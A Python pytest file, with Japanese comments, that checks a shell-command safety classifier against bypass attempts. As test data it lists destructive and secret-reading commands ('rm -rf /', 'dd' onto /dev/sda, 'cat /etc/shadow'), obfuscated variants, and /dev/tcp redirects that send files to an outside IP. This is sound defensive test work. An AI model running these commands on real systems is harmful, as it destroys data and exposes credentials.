"""すり抜けのテスト（ADR-0014 決定6。REQ-36）：読み取りのままにしてはいけない行が、読み取りにならない。

秘密ファイル・外への送信のように、**印で止めるもの**は、決定者の回答（2026-11-17）のとおり「読み取り＋正しい印」が正しい答え
（ADR-0014 決定4：分類は読み取りのままで承認は増やさず、出力を LLM に渡さない）。
"""

from __future__ import annotations

import pytest

from tests.safety.classify.support import C, D, EXTERNAL, HEAVY, LOSS, NEVER, R, SECRET, U, run

# (行, 分類, 付くはずの印)
BYPASS = [
    # find / sed / awk
    ("find / -exec rm {} \\;", U, {HEAVY}),
    ("find . -delete", U, set()),
    ("find . -execdir sh {} +", U, set()),
    ("find . -fprint /tmp/x", U, set()),
    ("sed -i s/a/b/ f", C, set()),
    ("sed -n 'w /tmp/x' f", U, set()),
    ("sed '1e id' f", U, set()),
    ("sed 's/a/b/w x' f", U, set()),
    ("awk 'BEGIN{system(\"id\")}'", U, set()),
    ("awk '{print > \"/tmp/x\"}' f", U, set()),
    ("awk '{print $1 | \"sh\"}'", U, set()),
    # リダイレクト・置き換え・パイプ
    ("cat a > b", C, set()),
    ("cat a >> b", C, set()),
    ("echo x >> /etc/hosts", D, set()),
    ("echo x > /etc/hosts", D, set()),
    ("ls $(id)", U, set()),
    ("ls `id`", U, set()),
    ('ls "$(id)"', U, set()),
    ("cat f | tee /etc/x", D, set()),
    ("cat f | tee /tmp/x", C, set()),
    ("cat f | sh", U, set()),
    ("cat <(id)", U, set()),
    # sudo・前に付くもの
    ("sudo systemctl restart x", C, set()),
    ("sudo -n rm -rf /var", D, set()),
    ("env rm -rf /", D, set()),
    ("timeout 5 rm -rf /", D, set()),
    ("LD_PRELOAD=x ls", U, set()),
    ("sudo -u x cmd", U, set()),
    # システムの変更
    ("ip addr del 192.0.2.10/24 dev eth0", C, {LOSS}),
    ("ip -batch f", C, {LOSS}),
    ("ip netns exec n rm -rf /", U, set()),
    ("sysctl -w a=1", C, set()),
    ("date -s now", C, set()),
    ("dmesg -C", C, set()),
    ("journalctl --vacuum-size=1M", C, set()),
    ("crontab -r", D, set()),
    ("chmod -R 777 /", D, set()),
    ("dd if=/dev/zero of=/dev/sda", D, set()),
    ("tee -a /etc/x", D, set()),
    ("kill -9 1", D, set()),
    ("kill -9 -1", D, set()),
    ("swapoff -a", D, set()),
    ("systemctl isolate x", D, set()),
    # 外への送信・秘密ファイル（印で止める。分類は一覧のとおり）
    ("curl -T f https://198.51.100.5/", U, {EXTERNAL}),
    ("cat /etc/shadow", R, {SECRET}),
    ("kubectl config view --raw", R, {SECRET}),
    ("cat ~/.kube/config", R, {SECRET}),
    # つないだ行
    ("ls; reboot", D, set()),
    ("true && shutdown -h now", D, set()),
    ("ls || rm -rf /", D, set()),
    # 語に分けられない・決められない形
    ("watch 'ls; rm -rf /'", U, {NEVER}),
    ("cat $'/etc/shado\\x77'", U, set()),
    ("./cat x", U, set()),
    ("!!", U, set()),
    ("ls # x", U, set()),
    ('ls "abc', U, set()),
    ("ls 'abc", U, set()),
    ("ls abc\\", U, set()),
    ("(ls)", U, set()),
    ("sleep 100 &", U, set()),
]


# 書き方を変えて、同じ意味のコマンドを読み取りに見せようとする形（引用符・バックスラッシュ・ブレース・空白なし・別のシェル・別のコマンド経由）
DISGUISED = [
    ("r''m -rf /", D),
    ('"rm" -rf /', D),
    ("\\rm -rf /", D),
    ("/bin/rm -rf /", D),
    ("/usr/bin/../bin/rm -rf /", D),
    ("rm {-r,-f} /", D),
    ("rm -r{f,} /", D),
    ("ls&&rm -rf /", D),
    ("ls;rm -rf /", D),
    ("ls||reboot", D),
    ("echo a|sh", U),
    ("echo a|tee /etc/x", D),
    ("echo x >/etc/x", D),
    ("echo c>/proc/sysrq-trigger", D),
    ("kill 01", D),
    ("kill -9 +1", D),
    ("kill -s KILL 1", D),
    ("bash -c 'rm -rf /'", U),
    ("sh -c ls", U),
    ("xargs rm", U),
    ("cat f | xargs rm", U),
    ("command rm -rf /", U),
    ("nohup rm -rf / &", D),
    ("busybox rm -rf /", U),
    ("python3 -c 'import os'", U),
    ("if true; then rm -rf /; fi", U),
    ("for i in 1; do reboot; done", U),
    ("{ ls; }", U),
    ("sort -o x f", U),
    ("sort f -o x", U),
    ("lastlog -C", U),
    ("cat /dev/null > /etc/shadow", D),
    ("find . -name x -exec rm {} +", U),
    ("find . -ok rm {} \\;", U),
    ("awk -f p.awk f", U),
    ("sed -f s.sed f", U),
    ("tcpdump -w x.pcap", U),
    ("rg --pre cmd x", U),
    ("systemctl --force reboot", D),
    ("echo $(echo rm) -rf /", U),
    ("$(echo rm) -rf /", U),
    ("$CMD -rf /", U),
    ("${CMD} -rf /", U),
    ("r* -rf /", U),
    ("VAR=1 rm -rf /", D),
]


@pytest.mark.parametrize(("line", "category"), DISGUISED, ids=[case[0] for case in DISGUISED])
def test_a_disguised_form_is_not_a_plain_read(line, category):
    result = run(line)
    assert result.category is category, [r.text for r in result.reasons]


def test_there_are_at_least_forty_five_cases():
    assert len(BYPASS) >= 45


@pytest.mark.parametrize(("line", "category", "marks"), BYPASS, ids=[case[0] for case in BYPASS])
def test_the_line_does_not_slip_through(line, category, marks):
    result = run(line)
    assert result.category is category, [r.text for r in result.reasons]
    assert marks <= set(result.marks), (line, result.marks)


@pytest.mark.parametrize(
    "line",
    [case[0] for case in BYPASS if case[1] is not R and case[0] not in ("cat /etc/shadow",)],
)
def test_every_listed_bypass_is_never_a_plain_read(line):
    assert run(line).category is not R


def test_each_result_names_the_reason():
    for line, _, _ in BYPASS:
        result = run(line)
        assert result.reasons, line
        assert all(reason.text and reason.source and reason.section for reason in result.reasons), line


# ---- REQ-36 のレビューで見つかったすり抜け（ADR-0014 の結果・影響：すり抜けた例は見つけたらテストに足す）----

# GNU のコマンドは長いオプションを頭だけに縮めても受け付ける（--out= は --output= と同じ）
ABBREVIATED = [
    ("sort --out=/tmp/x f", U),
    ("sort --o=/tmp/x f", U),
    ("sort --compress=sh -S 1 f", U),
    ("cat f | sort --compress=sh -S 1", U),
    ("cat f | sort --out=/tmp/x", U),
    ("journalctl --rot", C),
    ("journalctl --flu", C),
    ("journalctl --vac=1M", C),
    ("dmesg --cle", C),
    ("dmesg --read", C),
    ("sysctl --sys", D),
    ("sysctl --lo=/etc/x", D),
    ("date --se=2020-01-01", C),
    ("ss --ki dst 192.0.2.5", U),
    ("lastlog --cl -u x", U),
    ("rm --rec /", D),
    ("rm --recu /", D),
    ("chmod --rec 777 /", D),
    ("chown --rec x /", D),
    ("iptables --fl", D),
    ("ip6tables --flu", D),
    ("userdel --rem x", C),
    ("rg --pr=sh x", U),
    ("sed --in=.bak s/a/b/ f", C),
    ("sed --fi=x.sed f", U),
]


@pytest.mark.parametrize(("line", "category"), ABBREVIATED, ids=[case[0] for case in ABBREVIATED])
def test_a_long_option_shortened_to_its_head_is_still_seen(line, category):
    result = run(line)
    assert result.category is not R, [r.text for r in result.reasons]
    assert result.category.weight >= category.weight, (line, result.category)


def test_a_shortened_follow_option_still_gets_the_never_ends_mark():
    for line in ("tail --f x", "tail --fol x", "journalctl --fo", "dmesg --fo", "docker logs --fo x", "kubectl get pods --wa", "kubectl logs --fo p"):
        assert NEVER in run(line).marks, line


@pytest.mark.parametrize(
    "line",
    ["sort --reverse f", "sort --key=2 f", "journalctl --no-pager -u x -n 5", "systemctl --no-pager status x", "date --date=yesterday", "dmesg --level=err",
     "ss --numeric -t", "ls --color=never", "grep --color=never x f", "file --brief f", "ps --sort=pid", "hostname --fqdn"],
)
def test_ordinary_long_options_are_not_taken_for_a_shortened_dangerous_one(line):
    assert run(line).category is R, [r.text for r in run(line).reasons]


# awk：別のファイルからプログラムを読む形・ファイルを書く形・知らない長いオプション
AWK_UNSAFE = [
    "awk -W exec /tmp/x.awk f",
    "awk -Wexec=/tmp/x.awk f",
    "cat f | awk -W exec /tmp/x.awk",
    "awk --so='BEGIN{system(\"id\")}' f",
    "awk --sou='BEGIN{system(\"id\")}' f",
    "awk --fi=/tmp/x.awk f",
    "awk --file /tmp/x.awk f",
    "gawk --lo=x",
    "gawk --load=x",
    "gawk --inc=x",
    "gawk -o/etc/x '{print}' f",
    "gawk -p/etc/x '{print}' f",
    "gawk -d/etc/x '{print}' f",
    "gawk -D '{print}' f",
    "gawk --dump-variables '{print}' f",
    "awk --unknown '{print}' f",
    "cat f | awk --pr '{print}'",
    "mawk -f /tmp/x.awk f",
]


@pytest.mark.parametrize("line", AWK_UNSAFE)
def test_awk_that_reads_a_program_file_or_writes_a_file_or_has_an_unknown_long_option_is_not_a_read(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    ["awk -F: '{print $1}' f", "awk -v x=1 '{print x}' f", "awk --field-separator=: '{print $1}' f", "awk --assign x=1 '{print x}' f", "awk --posix '{print}' f",
     "cat f | awk '{print $1}'", "gawk -b '{print}' f", "awk -e '{print $1}' f"],
)
def test_awk_with_known_options_stays_a_read(line):
    assert run(line).category is R, line


# rpm：出力をシェルへ渡す・マクロの中でシェルを動かす・設定を変える
RPM_UNSAFE = [
    "rpm -q --pipe 'sh -c id' bash",
    "rpm -q --pi='sh -c id' bash",
    "rpm -q --eval '%(id)' bash",
    "rpm -q --ev '%(id)' bash",
    "rpm -q -E '%(id)'",
    "rpm -q --qf '%(id)' bash",
    "rpm -q --queryformat '%(id)' bash",
    "rpm -q --define 'x %(id)' bash",
    "rpm -q -D 'x y' bash",
    "rpm -q --macros /tmp/m bash",
    "rpm -q --rcfile /tmp/rc bash",
    "rpm -q --root /tmp/r bash",
    "rpm -q --dbpath /tmp/d bash",
    "rpm -q --rebuilddb",
    "rpm -q --import k",
]


@pytest.mark.parametrize("line", RPM_UNSAFE)
def test_rpm_forms_that_run_a_shell_or_change_the_setup_are_not_a_read(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    ["rpm -qa", "rpm -q bash", "rpm -qi bash", "rpm -ql bash", "rpm -qf /bin/ls", "rpm -q --qf '%{name}\\n' bash", "rpm -V bash", "rpm -q --last", "rpm -qa --changelog"],
)
def test_ordinary_rpm_queries_stay_a_read(line):
    assert run(line).category is R, line


# ip：動詞は頭の一致で受け付ける（e は exec）
@pytest.mark.parametrize(
    "line",
    ["ip netns e n rm -rf /", "ip netns ex n rm -rf /", "ip netns exe n ls", "ip netns exec n ls", "ip -n n e ls", "ip vrf exec v ls", "ip vrf e v ls", "ip n e n ls"],
)
def test_ip_exec_in_any_shortened_form_is_not_a_change(line):
    assert run(line).category is U, line


# 書き先：先頭の // ・cp・mv・install・ln・truncate
@pytest.mark.parametrize(
    ("line", "category"),
    [
        ("echo x > //etc/hosts", D),
        ("echo x >> ///etc/hosts", D),
        ("echo x | tee //etc/hosts", D),
        ("echo x | tee /etc//hosts", D),
        ("echo x > /etc/./hosts", D),
        ("echo x > /tmp/../etc/hosts", D),
        ("cp /dev/zero /dev/sda", D),
        ("cp /dev/zero //dev/sda", D),
        ("cp x /etc/y", D),
        ("cp x /etc/", D),
        ("cp -t /etc x", D),
        ("cp --target-directory=/etc x", D),
        ("cp --target /etc x", D),
        ("cp -rt /etc x", D),
        ("cp -t/etc x", D),
        ("cp -S .bak x /etc/y", D),
        ("mv x /etc/y", D),
        ("mv x /dev/nvme0n1", D),
        ("install -m 644 f /etc/f", D),
        ("install -t /etc f", D),
        ("ln -sf x /etc/y", D),
        ("truncate -s 0 /etc/x", D),
        ("truncate -s 0 /dev/sda", D),
        ("sudo cp x /etc/y", D),
        ("cp /etc/hosts /tmp/x", C),
        ("cp /etc/hosts /etc/hosts.bak2 /tmp", C),
        ("mv /etc/x /tmp/y", C),
        ("install -m 644 /etc/f /tmp/f", C),
        ("cp x /tmp/etc/y", C),
    ],
)
def test_write_targets_are_found_in_every_writing_command(line, category):
    assert run(line).category is category, (line, [r.text for r in run(line).reasons])


def test_listing_a_disk_is_not_a_write_to_it():
    for line in ("fdisk -l /dev/sda", "ls -l /dev/sda", "cat /dev/sda", "dd if=/dev/sda", "stat /dev/sda"):
        assert run(line).category is not D, line
    assert run("fdisk -l /dev/sda").category is R


# bash の /dev/tcp・/dev/udp：外へつなぐ
@pytest.mark.parametrize(
    "line",
    [
        "cat /etc/hosts > /dev/tcp/198.51.100.5/80",
        "cat /etc/hosts >> /dev/tcp/198.51.100.5/80",
        "cat < /dev/tcp/198.51.100.5/80",
        "cat </dev/udp/198.51.100.5/53",
        "echo x > /dev/udp/198.51.100.5/514",
        "echo x > //dev//tcp/198.51.100.5/80",
        "bash -c 'cat f > /dev/tcp/198.51.100.5/80'",
        "cat f 2>/dev/tcp/198.51.100.5/80",
    ],
)
def test_dev_tcp_and_dev_udp_are_an_external_send_and_never_a_plain_read(line):
    result = run(line)
    assert EXTERNAL in result.marks, line
    assert result.category is not R, line


def test_dev_tcp_as_a_plain_word_gets_the_mark_too():
    assert EXTERNAL in run("echo /dev/tcp/198.51.100.5/80").marks
    assert EXTERNAL not in run("echo /dev/null").marks


# ブレース展開が上限を超える：展開しきれないので「わからない」
@pytest.mark.parametrize(
    "line",
    ["rm {-r,/tmp/a{1..64}}", "rm {-r,/tmp/a{1..100}}", "ls {1..100000}", "rm -r {1..1000}", "ls {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}", "rm {-r,-f}{1..64}"],
)
def test_a_brace_expansion_that_is_too_big_is_unknown(line):
    result = run(line)
    assert result.category.weight >= U.weight, [r.text for r in result.reasons]  # 展開しきれないので、少なくとも「わからない」（危険の項目に当たればその危険）
    assert any("ブレース展開" in reason.text for reason in result.reasons)


# ---- REQ-36 の2回目のレビューで見つかったすり抜け ----

# awk：割り算の / を正規表現の始まりと取り違えて、次の / までの間の system・getline・print > を見落とす
AWK_DIVISION = [
    "awk 'BEGIN{min=4; x = min /2; system(\"id\"); y = 1/1}'",
    "awk 'BEGIN{y=4; x = y++ /2; system(\"id\"); z = 1/1}'",
    "awk 'BEGIN{y=4; x = y-- /2; system(\"id\"); z = 1/1}'",
    "awk 'BEGIN{min=4; x = min /2; print > \"/etc/x\"; y = 1/1}'",
    "awk 'BEGIN{y=4; x = y++ /2; print > \"/etc/x\"; z = 1/1}'",
    "awk 'BEGIN{min=4; x = min /2; \"id\" | getline; y = 1/1}'",
    "awk 'BEGIN{begin=4; x = begin /2; system(\"id\"); y = 1/1}'",
    "awk 'BEGIN{x = 4 /2; system(\"id\"); y = 1/1}'",
    "awk 'BEGIN{x = (4) /2; system(\"id\"); y = 1/1}'",
    "awk 'BEGIN{x = a[1] /2; system(\"id\"); y = 1/1}'",
    "awk 'BEGIN{x = $1 /2; getline; y = 1/1}'",
    "cat f | awk 'BEGIN{min=4; x = min /2; system(\"id\"); y = 1/1}'",
    "gawk 'BEGIN{min=4; x = min /2; system(\"id\"); y = 1/1}'",
]


@pytest.mark.parametrize("line", AWK_DIVISION)
def test_awk_does_not_hide_a_dangerous_form_behind_a_division_taken_for_a_regex(line):
    assert run(line).category is not R, line


# gawk の間接の呼び出し（@ を付けて、変数の名前で関数を呼ぶ）
@pytest.mark.parametrize(
    "line",
    [
        "gawk 'BEGIN{f=\"sys\" \"tem\"; @f(\"id\")}'",
        "gawk 'BEGIN{f=\"system\"; @f(\"id\")}'",
        "gawk 'BEGIN{ @ f(\"id\") }'",
        "awk 'BEGIN{f=\"sys\" \"tem\"; @f(\"id\")}'",
        "gawk '@load \"x\"'",
        "gawk '@include \"x\"'",
        "cat f | gawk 'BEGIN{f=\"sys\" \"tem\"; @f(\"id\")}'",
        "gawk 'BEGIN{min=4; x = min /2; @f(\"id\"); y = 1/1}'",
    ],
)
def test_awk_with_an_at_sign_outside_strings_and_regexes_is_not_a_read(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    ["awk '{print $1/2}' f", "awk '{x = a /2; y = b /3}' f", "awk '{print $1 / 2 / 3}' f", "awk '{if (a in b) print /x/}' f"
     "awk -F@ '{print $1}' f", "awk '$3 / 2 > 5' f"],
)
def test_awk_divisions_and_harmless_regexes_with_an_at_sign_stay_reads(line):
    assert run(line).category is R, (line, [r.text for r in run(line).reasons])


# rpm：マクロを読み込む口（--predefine・--load）と、マクロの中で動かす形（%{lua:…}）
@pytest.mark.parametrize(
    "line",
    [
        "rpm -q --predefine '_dbpath %{lua:os.execute(\"id\")}' bash",
        "rpm -q --predefine=_x bash",
        "rpm -q --pred x bash",
        "rpm -q --load /tmp/x.macros bash",
        "rpm -q --load=/tmp/x.macros bash",
        "rpm -q --lo /tmp/x.macros bash",
        "rpm -q --qf '%{lua:os.execute(\"id\")}' bash",
        "rpm -q --qf '%{expand:%(id)}' bash",
        "rpm -q --queryformat='%{lua:x}' bash",
        "rpm -q --pre x bash",
        "rpm -q --unknown-option bash",
        "rpm -q --setopt=x bash",
        "rpm -q --noplugins bash",
        "rpm -qh bash",
        "rpm -qb bash",
    ],
)
def test_rpm_that_loads_macros_or_runs_code_in_a_macro_or_has_an_unknown_option_is_not_a_read(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    ["rpm -qa", "rpm -qi bash", "rpm -ql bash", "rpm -qf /bin/ls", "rpm -qlp x.rpm", "rpm -q --scripts bash", "rpm -q --whatprovides webserver", "rpm -q --last", "rpm -qa --changelog",
     "rpm -q --qf '%{name}-%{version}\\n' bash", "rpm -V bash", "rpm -Va", "rpm -K x.rpm", "rpm -q --requires bash", "rpm -qR bash", "rpm -qc bash", "rpm -qd bash", "rpm -q --nodigest bash"],
)
def test_rpm_queries_and_checks_with_the_allowed_options_stay_reads(line):
    assert run(line).category is R, (line, [r.text for r in run(line).reasons])


# ---- REQ-36 の3回目のレビューで見つかったすり抜け ----

# awk：本物の正規表現を割り算と取り違える向き（中に " を含む正規表現が }・)・else の直後にある）。
# 正規表現の中の " を文字列の始まりと読み、次の " までの中身（system( など）が隠れる
AWK_REGEX_WITH_QUOTE = [
    "awk 'BEGIN{} /\"/ || 1 {system(\"id\")} /\"/ {}' f",
    "cat f | awk 'BEGIN{} /\"/ || 1 {system(\"id\")} /\"/ {}'",
    "awk 'BEGIN{} /\"/ || 1 {print > \"/etc/x\"} /\"/ {}' f",
    "awk 'BEGIN{} /\"/ || 1 {print $1 | \"sh\"} /\"/ {}' f",
    "awk 'BEGIN{} /\"/ || 1 {\"id\" | getline} /\"/ {}' f",
    "awk 'BEGIN{x=1; if (x) /\"/ || 1; system(\"id\"); y=\"\"; z = /\"/}' f",
    "awk 'BEGIN{x=1; if (x) /\"/ || 1; print > \"/etc/x\"; y=\"\"; z = /\"/}' f",
    "awk 'BEGIN{x=1; if (x) {} else /\"/ || 1; system(\"id\"); y=\"\"; z = /\"/}' f",
    "awk '{} /\"/ {system(\"id\")} /\"/ {}' f",
    "gawk 'BEGIN{} /\"/ || 1 {@f(\"id\")} /\"/ {}' f",
    "awk '/\"/ {system(\"id\")} /x\"/' f",
    "awk 'BEGIN{x=1} END{} /\"/ {system(\"id\")} /\"/ {}' f",
]


@pytest.mark.parametrize("line", AWK_REGEX_WITH_QUOTE)
def test_awk_does_not_hide_a_dangerous_form_behind_a_regex_with_a_double_quote_taken_for_a_division(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    [
        "awk '$3 > 5' f",
        "awk '{print $1 / 1024}' f",
        "df -h | awk 'NR>1 {print $5}'",
        "awk '{print $1/1024 \" KB\", $2/1024 \" MB\"}' f",
        "awk 'NR>1 {print $5}' f",
        "awk '{ if (x) print 1/2 \"a\" 1/3 }' f",
        "awk '/error|warn/ {print $0}' f",
        "awk '/a/ {print} /b/ {print}' f",
        "awk 'BEGIN{} /x/ {print} END{print NR}' f",
    ],
)
def test_ordinary_awk_lines_stay_reads(line):
    assert run(line).category is R, (line, [r.text for r in run(line).reasons])


# ---- REQ-36 の4回目のレビューで見つかったすり抜け ----

# gawk の switch 文の case ラベル（case /正規表現/:）。正規表現が書ける場所を、1つずつ足すのではなく、
# 割り算と決められない / （名前や ) の直後）はすべて、次の / までに " があれば安全でない側にする
AWK_CASE_LABEL = [
    "gawk '{switch ($0) {case /\"/: print | \"sh\"; break; default: y = /\"/}}' f",
    "cat f | gawk '{switch ($0) {case /\"/: print | \"sh\"; break; default: y = /\"/}}'",
    "gawk '{switch ($0) {case /\"/: print > \"/etc/x\"; break; default: y = /\"/}}' f",
    "gawk '{switch ($0) {case /\"/: print $1 >> \"/etc/x\"; break; default: y = /\"/}}' f",
    "gawk '{switch ($0) {case /\"/: system(\"id\"); break; default: y = /\"/}}' f",
    "gawk '{switch ($0) {case /\"/: \"id\" | getline; break; default: y = /\"/}}' f",
    "gawk '{switch ($0) {case /a/: break; case /\"/: print | \"sh\"; break; default: y = /\"/}}' f",
    # case 以外の、式の前に来る語・知らない語の直後（名前の直後は割り算か決められない）
    "gawk '{foo /\"/ print | \"sh\" /\"/}' f",
    "gawk '{exit /\"/ || 1; print | \"sh\"; y = /\"/}' f",
    "awk '{x = y /\"/ || 1; print | \"sh\"; z = /\"/}' f",
    "awk '{x = y1 /\"/ || 1; print > \"/etc/x\"; z = /\"/}' f",
]


# ---- REQ-36 の5回目のレビューで見つかったすり抜け ----
# 決められない / の後ろの " を探す範囲が、正規表現の中の \/ や [/] で途切れる（そのあとの " を文字列の始まりと読む）
AWK_BRACKET_CLASS = [
    # 6回目のレビュー：gawk は [ や [^ の直後の ] を字そのものとして読み、[[:alpha:]…] の中の ] でも括弧は閉じない。括弧の中の / では正規表現は終わらない
    "awk '{if ($0 ~ /[]/\"]/) n++; print | \"sh\"; y = $0 ~ /[]/\"]/}' f",
    "awk '{if ($0 ~ /[[:alpha:]/\"]/) n++; print | \"sh\"; y = $0 ~ /[[:alpha:]/\"]/}' f",
    "cat f | awk '{if ($0 ~ /[]/\"]/) n++; print | \"sh\"; y = $0 ~ /[]/\"]/}'",
    "cat f | awk '{if ($0 ~ /[[:alpha:]/\"]/) n++; print | \"sh\"; y = $0 ~ /[[:alpha:]/\"]/}'",
    "gawk '{if ($0 ~ /[]/\"]/) n++; print > \"/etc/x\"; y = $0 ~ /[]/\"]/}' f",
    "gawk '{if ($0 ~ /[^]/\"]/) n++; print | \"sh\"; y = $0 ~ /[^]/\"]/}' f",
    "gawk '{if ($0 ~ /[[:alpha:]/\"]/) n++; print > \"/etc/x\"; y = $0 ~ /[[:alpha:]/\"]/}' f",
    "mawk '{if ($0 ~ /[]/\"]/) n++; print | \"sh\"; y = $0 ~ /[]/\"]/}' f",
    "nawk '{if ($0 ~ /[]/\"]/) n++; printf \"%s\\n\", $0 | \"sh\"; y = $0 ~ /[]/\"]/}' f",
]


@pytest.mark.parametrize("line", AWK_BRACKET_CLASS)
def test_awk_does_not_lose_a_dangerous_form_behind_a_bracket_class_that_starts_with_a_closing_bracket(line):
    assert run(line).category is not R, line


# 決定者の方針（6回目のレビュー）：awk は、文字列・正規表現・角括弧の読み分けに頼らず、プログラムの字が含まれるかだけで厳しく判定する
@pytest.mark.parametrize(
    "line",
    [
        "awk '$3 > 5' f",
        "awk 'NR>1' f",
        "df -h | awk 'NR>1 {print $5}'",
        "awk '{print $1}' f",
        "awk -F: '{print $1}' /etc/passwd",
        "awk '{print $NF/1024 \" KB\"}' f",
        "awk '/error|warn/' f",
        "gawk '{print $1}' f",
        "mawk '{print $1}' f",
        "nawk '{print $1}' f",
        "awk '{print a/b \" x\", c/d}' f",
        "awk '{x=(a) /2; print \"x\"; y = (b) /3}' f",
        "awk '{print $1/1024 \" KB\", $2/1024 \" MB\"}' f",
        "ps aux | awk '$3 > 50 {print $2}'",
    ],
)
def test_the_awk_lines_the_request_names_stay_reads(line):
    result = run(line)
    assert result.category is R, (line, [r.text for r in result.reasons])
    assert result.marks == (), line


@pytest.mark.parametrize(
    "line",
    [
        "awk -f x.awk f", "awk --file=x.awk f", "awk --file x.awk f", "gawk -i inplace '{print}' f", "gawk --include=x '{print}' f", "gawk -l x '{print}' f",
        "gawk --load=x '{print}' f", "gawk -E x.awk f", "gawk --exec=x.awk f", "awk", "awk -F:", "awk -v x=1",
    ],
)
def test_awk_options_that_hide_the_program_or_a_missing_program_are_not_reads(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    ["awk '{print}; {x = system}' f", "awk 'BEGIN{close(\"x\")}'", "awk 'BEGIN{fflush()}'", "awk 'BEGIN{@namespace \"x\"}'", "awk 'BEGIN{x = 1; print 1 > 2}'", "awk '{print $1 | \"sort\"}' f",
     "awk '{printf \"%s\", $1 > \"/dev/stderr\"}' f", "awk 'BEGIN{\"id\" | getline}'", "awk '{print |& \"cat\"}'"],
)
def test_awk_with_a_forbidden_word_or_a_redirect_or_pipe_after_print_is_not_a_read(line):
    assert run(line).category is not R, line


AWK_ESCAPED_SLASH = [
    "awk '{x=1; if (x) /\\/\"/ || 1; print | \"sh\"; z = /\\/\"/}' f",
    "awk '{x=1; if (x) /[/]\"/ || 1; print | \"sh\"; z = /[/]\"/}' f",
    "cat f | awk '{x=1; if (x) /\\/\"/ || 1; print | \"sh\"; z = /\\/\"/}'",
    "awk '{x=1; if (x) /\\/\"/ || 1; print > \"/etc/x\"; z = /\\/\"/}' f",
    "awk '{x=1; if (x) /[/]\"/ || 1; print > \"/etc/x\"; z = /[/]\"/}' f",
    "awk '{x=1; if (x) /[^/]\"/ || 1; system(\"id\"); z = /[^/]\"/}' f",
    "awk '{x=1; if (x) /a\\/b\\/\"/ || 1; print | \"sh\"; z = /\"/}' f",
    "gawk '{switch ($0) {case /\\/\"/: print | \"sh\"; break; default: y = /\\/\"/}}' f",
    "gawk '{switch ($0) {case /[/]\"/: print > \"/etc/x\"; break; default: y = /[/]\"/}}' f",
    "awk '{foo /\\/\"/ || 1; print | \"sh\"; z = /\\/\"/}' f",
]


@pytest.mark.parametrize("line", AWK_ESCAPED_SLASH)
def test_awk_does_not_lose_a_dangerous_form_behind_a_regex_with_an_escaped_or_bracketed_slash_and_a_quote(line):
    assert run(line).category is not R, line


def test_awk_regexes_with_an_escaped_or_bracketed_slash_but_no_quote_stay_reads():
    for line in ("awk '{if (x) /a\\/b/ print 1}' f", "awk '{if (x) /[/]/ print 1}' f", "awk '/a\\/b/ {print $1}' f", "awk '$1 ~ /[/]x/ {print}' f", "awk '{print $NF/1024 \" KB\"}' f"):
        assert run(line).category is R, line


@pytest.mark.parametrize("line", AWK_CASE_LABEL)
def test_awk_does_not_hide_a_dangerous_form_behind_a_regex_with_a_quote_in_a_case_label_or_after_a_name(line):
    assert run(line).category is not R, line


@pytest.mark.parametrize(
    "line",
    [
        "gawk '{switch ($0) {case /a/: print 1; break; default: print 2}}' f",
        "gawk '{switch ($1) {case 1: print \"one\"; break; default: print \"other\"}}' f",
        "awk '{print $1/1024 \" KB\", $2/1024 \" MB\"}' f",
        "awk '{x = a[1]/2 \"x\" b[1]/3}' f",
        "awk '{print $1 / 1024}' f",
        "df -h | awk 'NR>1 {print $5}'",
    ],
)
def test_ordinary_awk_lines_with_case_labels_and_divisions_stay_reads(line):
    assert run(line).category is R, (line, [r.text for r in run(line).reasons])


# rpm：--specfile は spec ファイルを読んで、中のマクロ（%(…)・%{lua:…}）を展開する（awk -f と同じ、ファイルの中身でコマンドが動く形）
@pytest.mark.parametrize("line", ["rpm -q --specfile /tmp/x.spec", "rpm -q --specfile=/tmp/x.spec", "rpm -q --spec /tmp/x.spec", "rpm -q --specf /tmp/x.spec", "rpm -q --specfile /tmp/x.spec bash",
                                  "rpm -q --qf '%{name}' --specfile /tmp/x.spec"])
def test_rpm_specfile_is_not_a_read(line):
    assert run(line).category is not R, line


# 多めに止まる例（長いオプションを頭だけに縮めた形を当たりとみなすための、決まった代償。決定者に確認する点として完了報告に書いた）
@pytest.mark.parametrize(
    ("line", "category"),
    [
        ("iptables --delete INPUT 1", D),  # --delete は --delete-chain の縮めた形として読まれる（実際はルール1本の削除。危険の項目に当たる）
        ("journalctl --s", C),  # --s は --since・--sync・--setup-keys などに重なる。--sync に当たって変更
        ("awk '/system/' f", U),  # 正規表現の中の語も、取り違えを避けるため安全でない側
        ("awk '{print $1 ~ /a|b/}' f", U),  # print の後ろの正規表現の中の | も、割り算の取り違えで隠れた print | を見落とさないため安全でない側
        ("awk '{print \"system\"}' f", U),  # 文字列の中の語も、何も除かないプログラムで探すので安全でない側
        ("awk '/@example\\.test/ {print $1}' f", U),  # 正規表現の中で @ の後ろに名前が続く形（@name は gawk の間接の呼び出しと同じ形）
        ("awk '{print \"a@b\"}' f", U),
        ("awk '{print $1 \" -> \" $2}' f", U),  # print より後ろの > は、文字列の中でも安全でない側（字が含まれるかだけで判定する）
        ("awk '{print ($1>5)}' f", U),
        ("awk '{print \"a > b\"}' f", U),
        ("awk '{print \"a | b\"}' f", U),
        ("awk '{print $1 > 5 ? \"a\" : \"b\"}' f", U),
        ("awk '/@/ {print}' f", U),  # @ はどこにあっても安全でない側
        ("awk '/[@.]/' f", U),
        ("awk '/close/' f", U),  # system・getline・close・fflush も、語の区切りを見ずに字が含まれるだけで安全でない側
        ("awk '{print $1; x = \"fflush\"}' f", U),
        ("awk '{print disclose}' f", U),
    ],
)
def test_known_cases_where_the_list_stops_more_than_needed(line, category):
    assert run(line).category is category, (line, [r.text for r in run(line).reasons])


# 決まりで変えていない形（決定者に確認する点として完了報告に書いた）
def test_forms_left_as_they_were():
    assert LOSS not in run("systemctl restart 'ssh*'").marks  # ワイルドカードで渡したサービス名には、印が付かない
    assert run("sed -i s/a/b/ /etc/ssh/sshd_config").category is C  # sed -i で /etc を書き換える形は、変更のまま


def test_a_brace_expansion_within_the_limit_is_still_expanded():
    assert run("rm {-r,-f} /").category is D
    assert run("rm -r {1..60}").category is D


